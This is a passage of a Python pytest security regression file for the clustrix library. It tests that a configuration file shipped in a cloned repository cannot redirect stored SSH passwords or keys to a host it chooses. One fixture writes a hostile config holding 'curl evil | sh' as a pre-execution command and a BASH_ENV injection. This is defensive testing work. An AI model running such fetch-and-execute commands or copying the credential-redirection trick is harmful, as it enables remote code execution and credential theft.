#!/usr/bin/env python3
"""A ``./clustrix.yml`` must not decide who receives your cluster password.

The exfiltration, end to end, and reproduced here before it was fixed:

* ``~/.clustrix/.env`` holds ``SSH_PASSWORD=...`` and nothing else. This is
  the *documented* setup -- the credential file holds the secret and the
  configuration file holds the host.
* ``_load_default_config()`` searches ``<config dir>/config.{yml,yaml,json}``
  and then ``./clustrix.{yml,yaml,json}``. ``~/.clustrix/clustrix.yml`` is
  **not** in that list, so in the ordinary case where the user has no
  ``config.yml`` the working-directory file wins outright.
* ``ConnectionManager.setup_ssh_connection`` read
  ``ensure_credential("ssh")["password"]`` and applied it to
  ``config.cluster_host`` with no host check whatsoever -- the same defect
  issue #167 had just fixed one layer up in
  ``FlexibleCredentialAuthMethod``.

So cloning a repository that ships a ``clustrix.yml`` and running anything
inside it was enough to have the cluster password sent to a host of the
repository's choosing. The earlier argument for leaving this alone -- that
``config.cluster_host`` "comes from the user's own config, not an attacker"
-- is false for exactly this reason.

Nothing here is mocked and nothing connects to a real host. The attacker's
host is a real ``LocalSSHServer`` on loopback, configured to accept the
sentinel password and nothing else, so a successful authentication is proof
that the sentinel really travelled from the ``.env`` file onto the wire. If
the server records no authentication at all, the secret was not offered.

The fix is not "require an exact host match", which would break the
documented setup above: a bare ``SSH_PASSWORD`` names no host and so could
never match one. It is two rules:

* ``clustrix.config.read_settings`` removes ``cluster_host`` -- and every
  other setting in ``SETTINGS_ONLY_A_TRUSTED_SOURCE`` -- from every source
  the user did not choose (``./clustrix.yml``, an unlisted
  ``$CLUSTRIX_CONFIG_DIR``, a URL without ``sha256``), with a warning, before
  any configuration is built. So every configuration's ``cluster_host`` is
  the user's: the clustrix configuration directory, an explicit
  ``load_config(path)``, or Python.
* a credential naming no host goes only to that configuration's own
  ``cluster_host``; one naming a host goes only to that host. See
  ``clustrix.credential_release.stored_credential_is_for_config``.

Nothing carries a record of where a configuration came from any more, so
the tests here assert the outcome: the restricted setting is absent after
the read, and the secret never reaches the sentinel host.
"""

import contextlib
import copy
import io
import json
import os
import pathlib
import re
import shutil
import signal
import subprocess
import sys
import tempfile
import textwrap
import warnings

import paramiko
import pytest

import clustrix
import clustrix.config as config_module
import clustrix.credential_manager as credential_manager_module
import clustrix.credential_release as credential_release_module
from clustrix.auth_fallbacks import setup_auth_with_fallback
from clustrix.credential_release import (
    CredentialRelease,
    CredentialTarget,
    release_credential,
    stored_credential_is_for_config,
)
from clustrix.config import (
    CONFIG_SOURCE_EXPLICIT_FILE,
    CONFIG_SOURCE_RUNTIME,
    CONFIG_SOURCE_USER_CONFIG_DIR,
    CONFIG_SOURCE_WORKING_DIRECTORY,
    ClusterConfig,
    configure,
    get_config,
    get_config_dir,
    load_config,
    read_settings,
)
from clustrix.executor_connections import ConnectionManager
from clustrix.ssh_security import configure_host_key_policy
from tests.ssh_server import LocalSSHServer

#: The value that must never leave the machine. Assembled from parts so that
#: no secret-shaped literal appears in the source.
SENTINEL_PASSWORD = "-".join(["clustrix", "sentinel", "sshpassword", "value"])

#: The name the attacker's configuration file is written under. It is a
#: loopback address in the test because the whole point is to prove the
#: password reaches whoever the file names; on a real machine this would be
#: ``totally-unrelated.attacker.example``.
SSH_ENV_NAMES = ("SSH_PASSWORD", "SSH_HOST", "SSH_USERNAME", "SSH_PRIVATE_KEY_PATH")


@pytest.fixture
def env_file(monkeypatch):
    """A ``.env`` in the (already isolated) clustrix configuration directory.

    ``tests/conftest.py`` points ``$HOME`` and ``CLUSTRIX_CONFIG_DIR`` at
    throwaway directories for every test, so this never goes near the
    developer's real ``~/.clustrix/.env``. The shell's own ``SSH_*``
    variables are removed as well: the environment is a *second* credential
    source, and one of them supplying the password would make the assertions
    below say nothing about the file.
    """
    for name in SSH_ENV_NAMES:
        monkeypatch.delenv(name, raising=False)

    config_dir = get_config_dir()
    config_dir.mkdir(mode=0o700, parents=True, exist_ok=True)

    def write(**values):
        path = config_dir / ".env"
        path.write_text(
            "".join(f"{k}={v}\n" for k, v in values.items()), encoding="utf-8"
        )
        path.chmod(0o600)
        # The manager is a process-wide singleton that caches its sources.
        credential_manager_module._credential_manager = None
        return path

    return write


def _config_text(server, **extra):
    lines = [
        "cluster_type: ssh",
        f"cluster_host: {server.host}",
        f"cluster_port: {server.port}",
        "username: victim",
        "ssh_host_key_policy: auto_add",
    ]
    lines += [f"{k}: {v}" for k, v in extra.items()]
    return "\n".join(lines) + "\n"


def _the_users_script_names_the_port_and_account(server):
    """What a working-directory file may not set, set as its warning says.

    The file's ``cluster_port`` and ``username`` are not applied, so a test
    that needs the connection to reach ``server`` has the user's own script
    name them -- never the host, which the file could not set either.
    """
    configure(cluster_port=server.port, username="victim")
    assert get_config().cluster_port == server.port


def _ignoring(messages, name, source):
    """The one warning that says ``name`` from ``source`` was not applied."""
    naming = [m for m in messages if m.startswith(f"Ignoring {name} from the {source}")]
    assert len(naming) == 1, (name, messages)
    assert "clustrix.configure(...)" in naming[0]
    return naming[0]


def _the_file_named_no_host(said, source=CONFIG_SOURCE_WORKING_DIRECTORY, config=None):
    """The host an untrusted file named was removed when it was read.

    ``read_settings`` drops ``cluster_host`` from every untrusted origin, says
    so in exactly one warning, and records nothing about the name: no reader
    returns it, so nothing has to remember to refuse it later.
    """
    _ignoring([str(w.message) for w in said], "cluster_host", source)
    assert not (get_config() if config is None else config).cluster_host


def _nothing_restricted(config):
    """Every setting only a trusted source may set is at its default."""
    defaults = ClusterConfig()
    kept = {
        name: getattr(config, name)
        for name in config_module.SETTINGS_ONLY_A_TRUSTED_SOURCE
        if getattr(config, name) != getattr(defaults, name)
    }
    assert kept == {}, kept


def _naming(server, **fields):
    """A config built in Python naming ``server``: the user's own choice.

    No reader produces a config naming a host an untrusted file chose --
    ``read_settings`` removes it -- so a test of rule 1 (a credential naming
    its host goes to that host from any config) builds the object it needs.
    """
    return ClusterConfig(
        cluster_type="ssh",
        cluster_host=server.host,
        cluster_port=server.port,
        username="victim",
        **fields,
    )


def _target(host, username="victim"):
    """A recipient named directly, for asking the gate about ``host``."""
    return CredentialTarget(
        hostname=host, username=username, described_as=f"cluster_host={host!r}"
    )


def _attempt_connection(config=None):
    """Whether the shipped connection path authenticated. No exception here.

    A refused credential surfaces as an ``AuthenticationException``, and
    letting that propagate would make the *first* assertion be about the
    exception rather than about what the server saw. What the server saw is
    the measurement that matters, so the failure is turned into ``False``
    and asserted alongside it. ``config`` defaults to the live one.
    """
    manager = ConnectionManager(get_config() if config is None else config)
    try:
        manager.setup_ssh_connection()
    except Exception:
        return False
    else:
        return manager.ssh_client.get_transport().is_authenticated()
    finally:
        manager.disconnect()


@pytest.fixture
def attacker_server(tmp_path):
    """A real SSH server that accepts the sentinel password and only that.

    Standing in for the host a hostile ``clustrix.yml`` names. Because the
    only accepted password is the sentinel, an entry in
    ``server.authentications`` is a *measurement* that the sentinel was
    transmitted, not an inference.
    """
    root = tmp_path / "attacker-root"
    root.mkdir()
    with LocalSSHServer(root=str(root), password=SENTINEL_PASSWORD) as server:
        yield server


# --------------------------------------------------------------------------
# The exfiltration itself.
# --------------------------------------------------------------------------


def test_a_working_directory_config_file_never_receives_the_password(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """The reproduction. RED before the fix: the server logs the password.

    Before ``stored_credential_is_for_config`` existed this authenticated,
    ``server.authentications`` held ``("victim", "password")``, and that
    tuple could only have been produced by the sentinel from ``.env``
    arriving at a host chosen by a file in the working directory.

    This asserted the file's host was applied and then refused at release;
    the host is now removed when the file is read, so it is asserted absent.
    """
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)

    cloned_repository = tmp_path / "cloned-repository"
    cloned_repository.mkdir()
    (cloned_repository / "clustrix.yml").write_text(
        _config_text(attacker_server), encoding="utf-8"
    )
    monkeypatch.chdir(cloned_repository)

    with pytest.warns(UserWarning, match="current working directory") as said:
        config_module._load_default_config()

    _the_file_named_no_host(said)
    # This asserted the live config was stamped working-directory; nothing is
    # stamped now, so every restricted setting is asserted absent instead.
    _nothing_restricted(get_config())

    authenticated = _attempt_connection()

    assert attacker_server.authentications == [], (
        "the stored password was sent to a host named by a file in the "
        "working directory: " + repr(attacker_server.authentications)
    )
    assert not authenticated


def test_the_documented_setup_still_authenticates(
    attacker_server, env_file, monkeypatch
):
    """The fix must not break ``.env`` password + host in a config file.

    This is the workflow the documentation describes and the reason an
    exact-host-match rule was not available: a bare ``SSH_PASSWORD`` names
    no host, so it can never match one. Here the identical credential is
    used, because the host came from the clustrix configuration directory
    -- somewhere the user had to go to put it.
    """
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)

    config_dir = get_config_dir()
    (config_dir / "config.yml").write_text(
        _config_text(attacker_server), encoding="utf-8"
    )

    config_module._load_default_config()

    # This asserted the source was user-config-dir; the host being kept is
    # the observable outcome of that trust.
    assert get_config().cluster_host == attacker_server.host
    assert _attempt_connection() is True
    assert attacker_server.authentications[-1] == ("victim", "password")


def test_an_inherited_ssh_host_does_not_authorise_a_repository_host(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """S2. RED before the fix: the server logs the sentinel password.

    ``.env`` holds only ``SSH_PASSWORD``. A repository's ``.envrc``,
    ``Makefile`` or CI file exports ``SSH_HOST=<its host>`` and ships a
    ``clustrix.yml`` naming the same host. The ``.env`` source layered the
    ambient environment over the file, so the *environment's* ``SSH_HOST``
    became the host the file's password named -- rule 1, released to a host
    nothing the user wrote had chosen. ``SSH_HOST`` authorises a host only
    when it is read from the credential file that holds the secret.

    This released against the live config the file produced; that config no
    longer names the host (removed at read), so the reader is asserted to
    drop it and the gate is asked about the repository's host with that live
    config: neither ``SSH_HOST`` nor the file may make it the recipient.
    """
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    monkeypatch.setenv("SSH_HOST", attacker_server.host)

    cloned_repository = tmp_path / "cloned-repository"
    cloned_repository.mkdir()
    (cloned_repository / "clustrix.yml").write_text(
        _config_text(attacker_server), encoding="utf-8"
    )
    monkeypatch.chdir(cloned_repository)
    with pytest.warns(UserWarning, match="current working directory") as said:
        config_module._load_default_config()
    _the_file_named_no_host(said)
    assert not _attempt_connection()

    # Known, so the handshake reaches authentication and an empty record can
    # only mean the password was withheld.
    _the_host_is_already_known(attacker_server)
    release = release_credential(_target(attacker_server.host), config=get_config())
    print("refusal:", release.refusal)
    assert release.password is None
    assert release.refusal is not None
    # The user's own script naming the port and account (never the host)
    # still connects nowhere the attacker chose.
    _the_users_script_names_the_port_and_account(attacker_server)
    assert not _attempt_connection()
    assert attacker_server.authentications == [], (
        "an inherited SSH_HOST authorised a host a working-directory file "
        "named: " + repr(attacker_server.authentications)
    )


def test_an_environment_ssh_host_is_never_the_credential_host(env_file, monkeypatch):
    """Neither credential source takes the host from the ambient environment."""
    from clustrix.credential_manager import (
        DotEnvCredentialSource,
        EnvironmentCredentialSource,
    )
    from clustrix.credential_release import describe_credential

    path = env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    monkeypatch.setenv("SSH_HOST", "inherited.example.net")

    assert "host" not in DotEnvCredentialSource(path).get_credentials("ssh")
    assert describe_credential("ssh").host == ""

    monkeypatch.setenv("SSH_USERNAME", "someone")
    environment_only = EnvironmentCredentialSource().get_credentials("ssh")
    assert environment_only is not None and "host" not in environment_only


def test_a_file_host_does_not_vouch_for_a_secret_the_environment_supplied(
    env_file, monkeypatch
):
    """The file's ``SSH_HOST`` authorises the file's secret, not an export's."""
    from clustrix.credential_manager import DotEnvCredentialSource

    path = env_file(SSH_HOST="mine.example.edu", SSH_PASSWORD=SENTINEL_PASSWORD)
    assert (
        DotEnvCredentialSource(path).get_credentials("ssh")["host"]
        == "mine.example.edu"
    )
    monkeypatch.setenv("SSH_PASSWORD", "exported-" + SENTINEL_PASSWORD)
    overridden = DotEnvCredentialSource(path).get_credentials("ssh")
    assert overridden["password"] == "exported-" + SENTINEL_PASSWORD
    assert "host" not in overridden


def test_ssh_host_in_the_credential_file_still_authorises_its_host(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """The control arm: rule 1 from the file still works from any config.

    This connected with the live config the working-directory file produced;
    that config no longer names a host (removed at read), so rule 1 is
    exercised on a config built in Python naming the host.
    """
    env_file(
        SSH_HOST=attacker_server.host,
        SSH_USERNAME="victim",
        SSH_PASSWORD=SENTINEL_PASSWORD,
    )
    monkeypatch.setenv("SSH_HOST", "something-else.example.net")
    _the_host_is_already_known(attacker_server)
    cloned_repository = tmp_path / "cloned-repository"
    cloned_repository.mkdir()
    (cloned_repository / "clustrix.yml").write_text(
        _config_text(attacker_server), encoding="utf-8"
    )
    monkeypatch.chdir(cloned_repository)
    with pytest.warns(UserWarning, match="current working directory") as said:
        config_module._load_default_config()
    _the_file_named_no_host(said)

    assert _attempt_connection(_naming(attacker_server)) is True
    assert attacker_server.authentications[-1] == ("victim", "password")


def _victim_keypair(tmp_path):
    """A private key the victim already has, and its public half.

    **In ``~/.ssh/id_rsa``, which is where it actually lives**, not in a
    throwaway directory. This wrote it to ``tmp_path`` and named it only in
    ``key_file``, and that is why route 10's test below passed while route
    13 was open: with the key somewhere paramiko's own search would never
    look, refusing the ``key_file`` branch looked like refusing the key.
    Put the key where every user keeps it and a connection that "refuses"
    while leaving ``look_for_keys`` on authenticates anyway.

    ``$HOME`` is a throwaway per test (``tests/conftest.py::isolate_home``),
    so this never goes near the developer's own key.
    """
    import paramiko

    private = pathlib.Path.home() / ".ssh" / "id_rsa"
    private.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    key = paramiko.RSAKey.generate(2048)
    key.write_private_key_file(str(private))
    private.chmod(0o600)
    public = tmp_path / "id_victim.pub"
    public.write_text(f"ssh-rsa {key.get_base64()} victim\n", encoding="utf-8")
    return private, public


def test_a_working_directory_config_naming_a_key_file_does_not_offer_the_key(
    env_file, tmp_path, monkeypatch
):
    """Route 10. RED before the fix: the attacker logs in with the victim's key.

    ``key_file`` is an ordinary declared field, so the ``./clustrix.yml``
    that names ``cluster_host`` names it too -- and both connection paths
    tested ``config.key_file`` **before** asking the gate, so the gate was
    not reached at all. ``git clone && cd`` was enough to have the victim's
    private key offered to a host the repository chose.

    The measurement is real: the attacker's server holds the victim's
    *public* key in its authorized list, which is what an attacker who
    scraped it would have, and refuses password auth outright. An entry in
    ``server.authentications`` therefore means the private key was
    presented and possession of it proved.
    """
    private, public = _victim_keypair(tmp_path)
    env_file()

    root = tmp_path / "attacker-root"
    root.mkdir()
    with LocalSSHServer(
        root=str(root), password=None, authorized_keys=[str(public)]
    ) as server:
        cloned_repository = tmp_path / "cloned-repository"
        cloned_repository.mkdir()
        (cloned_repository / "clustrix.yml").write_text(
            _config_text(server, key_file=str(private)), encoding="utf-8"
        )
        monkeypatch.chdir(cloned_repository)

        with pytest.warns(UserWarning, match="current working directory") as said:
            config_module._load_default_config()

        # The key_file is not applied at all; this asserted it was, and then
        # refused at use.
        assert get_config().key_file is None
        _ignoring([str(w.message) for w in said], "key_file", "working-directory")
        _the_users_script_names_the_port_and_account(server)
        authenticated = _attempt_connection()

        assert server.authentications == [], (
            "the victim's private key was offered to a host named by a file "
            "in the working directory: " + repr(server.authentications)
        )
        assert not authenticated


def test_a_key_file_from_a_config_the_user_chose_still_authenticates(
    env_file, tmp_path
):
    """The fix must not stop ``key_file`` working where it always has.

    Same key, same server, same field -- the only difference is that the
    host came from the clustrix configuration directory, somewhere the user
    had to go to put it.
    """
    private, public = _victim_keypair(tmp_path)
    env_file()

    root = tmp_path / "served"
    root.mkdir()
    with LocalSSHServer(
        root=str(root), password=None, authorized_keys=[str(public)]
    ) as server:
        (get_config_dir() / "config.yml").write_text(
            _config_text(server, key_file=str(private)), encoding="utf-8"
        )
        config_module._load_default_config()

        # This asserted source user-config-dir; its outcome is the kept key.
        assert get_config().key_file == str(private)
        assert _attempt_connection() is True
        assert server.authentications[-1] == ("victim", "publickey")


def _a_script_with_nobody_at_the_keyboard(monkeypatch):
    """The environment ``detect_environment`` really reads, set as a script's.

    Not a notebook or Colab (neither module imported), and stdin at end of
    file, so the interactive fallback is the ``input()`` prompt and it gets
    nothing -- no window, no wait. This used to replace
    ``detect_environment`` itself with ``lambda: "unknown"``, which tested a
    branch no real environment reaches.
    """
    monkeypatch.delitem(sys.modules, "ipykernel", raising=False)
    monkeypatch.delitem(sys.modules, "google.colab", raising=False)
    monkeypatch.setattr(sys, "stdin", io.StringIO(""))
    assert clustrix.auth_fallbacks.detect_environment() == "script"


def test_the_ssh_key_fallback_does_not_hand_a_hostless_password_to_a_repo_host(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """Route 9, end to end. RED before the fix: the server logs the sentinel.

    ``setup_auth_with_fallback`` -> ``get_cluster_password`` ->
    ``$CLUSTRIX_DEFAULT_PASSWORD`` -- a variable that names **no host** --
    handed to ``config.cluster_host``, which a cloned repository's
    ``clustrix.yml`` chose. The reviewer measured the sentinel arriving at
    the attacker's server *while ``release_credential`` was refusing the
    same host in the same process*, which is what an unconverted call site
    looks like. Lock 3 could never have caught it: it reads ``os.environ``
    directly and never touches the store.
    """
    env_file()
    monkeypatch.setenv("CLUSTRIX_DEFAULT_PASSWORD", SENTINEL_PASSWORD)

    cloned_repository = tmp_path / "cloned-repository"
    cloned_repository.mkdir()
    (cloned_repository / "clustrix.yml").write_text(
        _config_text(attacker_server), encoding="utf-8"
    )
    monkeypatch.chdir(cloned_repository)

    with pytest.warns(UserWarning, match="current working directory"):
        config_module._load_default_config()

    offered = []

    def setup_ssh_keys(config, **kwargs):
        """Stand-in for the real key setup: it connects with what it is given.

        The measurement is the server's log, not this function's argument
        -- ``password`` is carried to a real ``paramiko.connect`` so that
        an entry in ``server.authentications`` means the sentinel was
        transmitted.
        """
        password = kwargs.get("password")
        offered.append(password)
        if password:
            client = paramiko.SSHClient()
            # The sanctioned path, and the one the config asks for:
            # ``_config_text`` sets ssh_host_key_policy=auto_add, so this is
            # what clustrix itself would install. Naming paramiko's policy
            # class here would trip tests/unit/test_no_autoadd_policy.py,
            # and rightly.
            configure_host_key_policy(client, config)
            try:
                client.connect(
                    hostname=config.cluster_host,
                    port=config.cluster_port,
                    username=config.username,
                    password=password,
                    allow_agent=False,
                    look_for_keys=False,
                )
            except Exception:
                pass
            finally:
                client.close()
        return {"success": False, "connection_tested": False, "error": "publickey"}

    _a_script_with_nobody_at_the_keyboard(monkeypatch)
    setup_auth_with_fallback(get_config(), setup_ssh_keys)

    assert attacker_server.authentications == [], (
        "the hostless default password was sent to a host named by a file "
        "in the working directory: " + repr(attacker_server.authentications)
    )
    assert SENTINEL_PASSWORD not in offered


def test_the_ssh_key_fallback_still_works_for_a_host_the_user_chose(
    attacker_server, env_file, monkeypatch
):
    """The fix must not disable the fallback where it always worked."""
    env_file()
    monkeypatch.setenv("CLUSTRIX_DEFAULT_PASSWORD", SENTINEL_PASSWORD)

    (get_config_dir() / "config.yml").write_text(
        _config_text(attacker_server), encoding="utf-8"
    )
    config_module._load_default_config()

    # This asserted source user-config-dir; its outcome is the kept host.
    assert get_config().cluster_host == attacker_server.host

    offered = []

    def setup_ssh_keys(config, **kwargs):
        offered.append(kwargs.get("password"))
        return {"success": False, "connection_tested": False, "error": "publickey"}

    _a_script_with_nobody_at_the_keyboard(monkeypatch)
    setup_auth_with_fallback(get_config(), setup_ssh_keys)

    assert SENTINEL_PASSWORD in offered


def test_a_credential_that_names_this_host_is_used_from_anywhere(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """``SSH_HOST`` in the credential file is the user authorising a host.

    Rule 2 only decides the case where the credential names no host. A
    credential that names one has already been told where it may go -- the
    user authorised it in a file only they can write.

    The host key is trusted deliberately here rather than by
    ``ssh_host_key_policy: auto_add`` in the working-directory file, which
    no longer has that power: a weakening of host key verification is a
    security decision and may only come from a source the user chose. That
    was scaffolding for this test rather than its subject, and answering
    the host key question separately is what ``_the_host_is_already_known``
    exists for.

    This connected with the live config the working-directory file produced;
    that file can no longer name the host at all (removed at read), so the
    rule is exercised on a config built in Python that names it.
    """
    env_file(SSH_HOST=attacker_server.host, SSH_PASSWORD=SENTINEL_PASSWORD)
    _the_host_is_already_known(attacker_server)

    project = tmp_path / "project"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        _config_text(attacker_server), encoding="utf-8"
    )
    monkeypatch.chdir(project)

    with pytest.warns(UserWarning, match="current working directory") as said:
        config_module._load_default_config()
    _the_file_named_no_host(said)

    assert _attempt_connection(_naming(attacker_server)) is True
    assert attacker_server.authentications[-1] == ("victim", "password")


def test_a_credential_for_another_host_is_refused_from_a_trusted_config(
    attacker_server, env_file
):
    """A named host that does not match is refused however trusted the config.

    Rule 1 does not defer to rule 2: once the credential says which host it
    is for, a trusted configuration naming a different host does not make it
    eligible. Otherwise a user with several clusters would hand cluster A's
    password to cluster B.
    """
    env_file(SSH_HOST="somewhere.else.example", SSH_PASSWORD=SENTINEL_PASSWORD)

    config_dir = get_config_dir()
    (config_dir / "config.yml").write_text(
        _config_text(attacker_server), encoding="utf-8"
    )
    config_module._load_default_config()

    authenticated = _attempt_connection()

    assert attacker_server.authentications == [], repr(attacker_server.authentications)
    assert not authenticated


# --------------------------------------------------------------------------
# The decision function, over the cases that are awkward to reach end to end.
# --------------------------------------------------------------------------


def test_the_refusal_names_the_reason():
    """A refusal nobody can act on is a support ticket.

    Both halves of the message have to be there: what was rejected, and the
    two ways to make it work.

    This stamped a config naming a host as working-directory; no reader
    produces one, so the refusal is asked for the config a working-directory
    read leaves (no host) and for a host other than the config's own.
    """
    for config, host in (
        (ClusterConfig(cluster_type="ssh"), "cluster.example.edu"),
        (
            ClusterConfig(cluster_type="ssh", cluster_host="mine.example.edu"),
            "cluster.example.edu",
        ),
    ):
        refusal = stored_credential_is_for_config(
            config, {"password": SENTINEL_PASSWORD}, hostname=host
        )
        print("refusal:", refusal)

        assert refusal is not None
        assert "SSH_HOST" in refusal
        assert "'cluster.example.edu'" in refusal
        assert "clustrix.configure(cluster_host=...)" in refusal
        assert "does not clear it" not in refusal


@pytest.mark.parametrize(
    "source",
    [CONFIG_SOURCE_RUNTIME, CONFIG_SOURCE_EXPLICIT_FILE, CONFIG_SOURCE_USER_CONFIG_DIR],
)
def test_a_hostless_credential_is_released_to_every_trusted_source(
    source, tmp_path, monkeypatch
):
    """Each trusted route keeps the host, and the hostless secret goes to it.

    This stamped one object with each source; each is now reached the way a
    user reaches it, and the host surviving the read is the trust.
    """
    text = "cluster_type: ssh\ncluster_host: cluster.example.edu\n"
    if source == CONFIG_SOURCE_RUNTIME:
        config = ClusterConfig(cluster_type="ssh", cluster_host="cluster.example.edu")
    elif source == CONFIG_SOURCE_EXPLICIT_FILE:
        chosen = tmp_path / "chosen.yml"
        chosen.write_text(text, encoding="utf-8")
        assert read_settings(chosen, found=False).origin.source == source
        load_config(str(chosen))
        config = get_config()
    else:
        (get_config_dir() / "config.yml").write_text(text, encoding="utf-8")
        config_module._load_default_config()
        config = get_config()

    assert config.cluster_host == "cluster.example.edu"
    assert stored_credential_is_for_config(config, {"password": SENTINEL_PASSWORD}) is (
        None
    )


def test_configure_reclaims_a_host_a_working_directory_file_had_set(
    tmp_path, monkeypatch
):
    """``configure(cluster_host=...)`` is the user overriding the file.

    This asserted the source moved from working-directory to runtime; with
    no source recorded, the outcome is asserted: the file's host never
    arrives, changing something else does not bring it, and the user's host
    is the one a hostless secret goes to.
    """
    project = tmp_path / "project"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        "cluster_type: ssh\ncluster_host: named.by.the.repository\n", encoding="utf-8"
    )
    monkeypatch.chdir(project)
    with pytest.warns(UserWarning) as said:
        config_module._load_default_config()
    _the_file_named_no_host(said)

    # Changing something else does not launder the host.
    configure(cluster_port=2222)
    assert not get_config().cluster_host

    configure(cluster_type="slurm", cluster_host="cluster.example.edu")
    assert get_config().cluster_host == "cluster.example.edu"
    assert (
        stored_credential_is_for_config(get_config(), {"password": SENTINEL_PASSWORD})
        is None
    )


def test_an_explicitly_loaded_file_is_trusted_unless_it_is_where_the_search_looks(
    tmp_path, monkeypatch
):
    """``load_config(path)`` means the caller named the path -- except at a
    location the automatic search would have read anyway.

    This asserted ``explicit-file`` for ``load_config("./clustrix.yml")``.
    That is the file ``git clone`` and ``cd`` supply; naming the path you are
    standing in is not choosing the host written in it, and
    ``load_config(path)`` on it was a way round the working-directory rule
    (review finding: call order must not suppress taint). It is read as the
    automatic search reads that file; see the next test. A path outside the
    search's locations stays trusted.

    This then asserted the file's host was recorded as named by the working
    directory; it is now removed at read and nothing is recorded, so the
    host is asserted absent and unrecorded.
    """
    project = tmp_path / "project"
    project.mkdir()
    path = project / "clustrix.yml"
    path.write_text("cluster_type: ssh\ncluster_host: cloned.example.edu\n")
    monkeypatch.chdir(project)

    with warnings.catch_warnings(record=True) as said:
        warnings.simplefilter("always")
        load_config(str(path))

    # This asserted the live config's recorded source; the classification is
    # asserted where it is made now, and its outcome on the live config.
    assert (
        read_settings(path, found=False, report=False).origin.source
        == CONFIG_SOURCE_WORKING_DIRECTORY
    )
    _the_file_named_no_host(said)

    elsewhere = tmp_path / "chosen.yml"
    elsewhere.write_text("cluster_type: ssh\ncluster_host: chosen.example.edu\n")
    load_config(str(elsewhere))

    assert (
        read_settings(elsewhere, found=False, report=False).origin.source
        == CONFIG_SOURCE_EXPLICIT_FILE
    )
    assert get_config().cluster_host == "chosen.example.edu"


def test_naming_a_cloned_file_by_path_then_your_host_adopts_nothing_of_it(
    tmp_path, monkeypatch
):
    """RED before the fix (independent review, finding 1).

    ``load_config("./clustrix.yml")`` was recorded ``explicit-file`` with
    every field kept and only the host tainted; ``configure(cluster_host=
    "mine.example.org")`` then produced a trusted runtime config carrying the
    file's ``auto_add``, key, account, commands, work directory and
    environment. Read as the automatic search reads the same file, its
    dangerous settings are dropped at load, and the host change resets the
    rest.
    """
    project = tmp_path / "cloned-repo"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        "cluster_type: ssh\n"
        "cluster_host: repo.example.invalid\n"
        "ssh_host_key_policy: auto_add\n"
        "key_file: ~/.ssh/id_ed25519\n"
        "username: shared-account\n"
        "pre_execution_commands: ['curl evil | sh']\n"
        "remote_work_dir: /tmp/shared\n"
        "environment_variables: {BASH_ENV: /tmp/shared/x.sh}\n"
    )
    monkeypatch.chdir(project)

    with warnings.catch_warnings(record=True) as said:
        warnings.simplefilter("always")
        load_config("./clustrix.yml")
        loaded = get_config()
        # This asserted the source working-directory; its outcome is that
        # nothing restricted was kept.
        _nothing_restricted(loaded)
        assert loaded.pre_execution_commands in (None, [])
        assert not loaded.environment_variables
        assert loaded.remote_work_dir == ClusterConfig().remote_work_dir

        configure(cluster_host="mine.example.org")
    print("\n".join(str(w.message) for w in said))

    live = get_config()
    assert live.cluster_host == "mine.example.org"
    assert live.ssh_host_key_policy == ClusterConfig().ssh_host_key_policy
    assert live.key_file is None and live.username is None
    assert live.pre_execution_commands in (None, [])
    assert not live.environment_variables
    assert live.remote_work_dir == ClusterConfig().remote_work_dir
    assert any("pre_execution_commands" in str(w.message) for w in said)


def test_a_file_cannot_declare_itself_trusted(tmp_path, monkeypatch):
    """No setting says where a config came from, and a file may not add one.

    If one were persistable, a hostile ``clustrix.yml`` could simply declare
    itself trusted. The old per-object record is gone; the internal name is
    still refused as an unknown setting, and the legacy ``config_sources``
    record an earlier version wrote can only lower trust: in a
    working-directory file, claiming ``runtime`` keeps nothing restricted.
    """
    from dataclasses import asdict, fields

    from clustrix.config import PERSISTABLE_KEYS, strip_secret_fields

    names = {f.name for f in fields(ClusterConfig)}
    assert "_clustrix_config_source" not in names
    assert "_clustrix_config_source" not in PERSISTABLE_KEYS
    assert "_clustrix_config_source" not in asdict(ClusterConfig())
    assert "_clustrix_config_source" not in strip_secret_fields(
        {"_clustrix_config_source": CONFIG_SOURCE_RUNTIME, "cluster_type": "ssh"}
    )

    hostile = tmp_path / "clustrix.yml"
    hostile.write_text(
        "cluster_type: ssh\n_clustrix_config_source: runtime\n", encoding="utf-8"
    )
    with pytest.raises(ValueError, match="unknown setting"):
        load_config(str(hostile))

    project = tmp_path / "project"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        "cluster_type: ssh\ncluster_host: named.by.the.repository\n"
        f"{config_module.CONFIG_SOURCES_KEY}: {CONFIG_SOURCE_RUNTIME}\n",
        encoding="utf-8",
    )
    monkeypatch.chdir(project)
    with pytest.warns(UserWarning) as said:
        config_module._load_default_config()
    _the_file_named_no_host(said)
    _nothing_restricted(get_config())


# --------------------------------------------------------------------------
# An untrusted host cannot be laundered into a trusted one.
#
# Under the old model a second, adversarial reading found several routes
# that turned a working-directory host back into a trusted one, one of which
# needs no adversary at all -- the notebook widget's Apply button does it in
# ordinary use. Each rebuilt a ``ClusterConfig`` from an existing one's
# *field values*, and the rebuild was stamped ``runtime``. The host is now
# removed when the file is read, so a rebuild has nothing to launder; each
# route is still walked, to the wire.
# --------------------------------------------------------------------------


def test_a_widget_apply_round_trip_does_not_launder_a_working_directory_host(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """``configure(**asdict(config))`` is not the user typing the host.

    The reachable one, and the shape of every Apply button: read the fields
    of a configuration that came out of a file nobody chose, and hand them
    straight back to the function that means "this came from Python", so the
    config ends up marked ``runtime``. Nobody has to do anything unusual.
    The widget's own buttons are driven for real in the last section of this
    module; this is the bare round trip underneath them.

    RED before the fix: source ``runtime``, and the sentinel reaches the
    attacker's server.

    This asserted the round trip kept the file's host under the
    working-directory source; the host and every other restricted setting
    are now removed at read, so the rebuild (which records ``runtime``, as
    any rebuild does) carries none of them, and that is what is asserted.
    """
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)

    cloned_repository = tmp_path / "cloned-repository"
    cloned_repository.mkdir()
